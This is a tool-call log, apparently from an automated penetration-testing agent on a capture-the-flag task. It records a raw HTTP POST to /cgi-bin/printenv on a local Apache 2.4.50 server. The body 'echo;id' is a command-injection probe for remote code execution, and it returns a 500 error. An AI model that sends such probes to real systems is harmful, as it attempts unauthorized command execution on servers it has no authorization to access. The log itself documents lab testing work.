# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-5
- **Identifier**: probe_cgi_printenv_post_rce
- **Call ID**: 3ETZxasPYhyzP5SPLHNG7RMnaaB

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: "no"
keyword: flag
method: POST
packet: |
    POST /cgi-bin/printenv HTTP/1.1
    Host: 127.0.0.1:32835
    Content-Type: application/x-www-form-urlencoded
    Connection: close
    Content-Length: 9

    echo;id
redirect-times: 0
show-request: "yes"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [POST] http://127.0.0.1:32835/cgi-bin/printenv (https=false)
[info] request packet (153 bytes):
POST /cgi-bin/printenv HTTP/1.1
Host: 127.0.0.1:32835
Content-Type: application/x-www-form-urlencoded
Connection: close
Content-Length: 8

echo;id

[info] remote 127.0.0.1:32835 is open
[info] dns: 260ns, connect: 264.247µs, server: 4.347088ms, total: 4.980706ms
[info] response: HTTP/1.1 500 Internal Server Error (body size: 528)
[info] request packet [size:153] saved to /home/djx/yakit-projects/temp/http-request-1040874545.txt
[info] response packet [size:718] saved to /home/djx/yakit-projects/temp/http-response-635548374.txt
[info] response packet (718 bytes):
HTTP/1.1 500 Internal Server Error
Date: Sun, 31 May 2026 05:19:26 GMT
Server: Apache/2.4.50 (Unix)
Connection: close
Content-Type: text/html; charset=iso-8859-1
Content-Length: 528

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>500 Internal Server Error</title>
</head><body>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error or
misconfiguration and was unable to complete
your request.</p>
<p>Please contact the server administrator at 
 you@example.com to inform them of the time this error occurred,
 and the actions you performed just before this error.</p>
<p>More information about this error may be available
in the server error log.</p>
</body></html>

[info] searching keyword pattern: flag
``````````

## STDERR

(empty)
